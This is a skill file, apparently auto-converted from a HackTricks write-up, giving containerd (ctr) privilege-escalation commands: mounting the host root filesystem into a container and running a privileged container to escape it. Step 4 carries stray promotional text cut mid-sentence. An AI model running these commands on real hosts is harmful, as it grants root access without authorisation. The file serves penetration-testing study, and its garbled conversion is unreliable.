---
id: challenge-containerd-ctr-privilege-escalation-f205ea
name: Containerd (ctr) Privilege Escalation
description: Go to the following link to learn what is containerd and ctr: {% content-ref url="../../network-services-pentesting/2375-pentesting-docker.md" %} 2375-pentesting-docker.md {% endcontent-ref %}
category: forensics
triggers: [containerd ctr privilege escalation, registry_analysis, unknown, containerd, ctr, privilege, escalation]
tools: [docker]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-4265946eed61
source_type: challenge
version: 1.0.0
level: technique
depends_on: [forensics-category-overview]
references: [skill:forensics-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Containerd (ctr) Privilege Escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-4265946eed61.json` (`TECH-16D82B608074D0C7`)
**Source validation:** `imported`

## When to use

- Containerd (ctr) Privilege Escalation
- registry_analysis
- Unknown

## Steps

### 1. PE 1

if you find that a host contains the ctr command: You can list the images: And then run one of those images mounting the host root folder to it:

```bash
which ctr
/usr/bin/ctr
```

### 2. PE 1 (command 2)

if you find that a host contains the ctr command: You can list the images: And then run one of those images mounting the host root folder to it:

```bash
ctr image list
REF                                  TYPE                                                 DIGEST                                                                  SIZE      PLATFORMS   LABELS
registry:5000/alpine:latest application/vnd.docker.distribution.manifest.v2+json sha256:0565dfc4f13e1df6a2ba35e8ad549b7cb8ce6bccbc472ba69e3fe9326f186fe2 100.1 MiB linux/amd64 -
registry:5000/ubuntu:latest application/vnd.docker.distribution.manifest.v2+json sha256:ea80198bccd78360e4a36eb43f386134b837455dc5ad03236d97133f3ed3571a 302.8 MiB linux/amd64 -
```

### 3. PE 1 (command 3)

if you find that a host contains the ctr command: You can list the images: And then run one of those images mounting the host root folder to it:

```bash
ctr run --mount type=bind,src=/,dst=/,options=rbind -t registry:5000/ubuntu:latest ubuntu bash
```

### 4. PE 2

Run a container privileged and escape from it.\ You can run a privileged container as: Then you can use some of the techniques mentioned in the following page to escape from it abusing privileged capabilities: {% content-ref url="docker-security/" %} docker-security {% endcontent-ref %} Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the

```bash
ctr run --privileged --net-host -t registry:5000/modified-ubuntu:latest ubuntu bash
```

## Placeholders to review

`REF`, `TYPE`, `DIGEST`, `SIZE`, `PLATFORMS`, `LABELS`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
